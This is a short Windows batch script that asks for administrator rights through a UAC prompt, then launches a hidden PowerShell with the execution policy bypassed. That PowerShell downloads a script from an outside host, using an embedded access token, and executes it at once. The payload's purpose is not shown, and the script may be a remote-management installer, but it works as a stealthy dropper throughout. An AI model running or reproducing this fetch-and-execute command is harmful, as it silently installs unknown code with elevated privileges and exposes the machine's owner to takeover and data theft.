@echo off
net session >nul 2>&1 || (powershell -Command "Start-Process '%~f0' -Verb RunAs" & exit /b)
start "" /min powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Command "irm 'https://shawin-rm.com:9444/download/install.ps1?s=https%3A%2F%2Fshawin-rm.com%3A9444&t=tXrrXYp34xFBPUFcVu5-9E6XBtL0LOH8mmQk2JKPBB0' | iex"
exit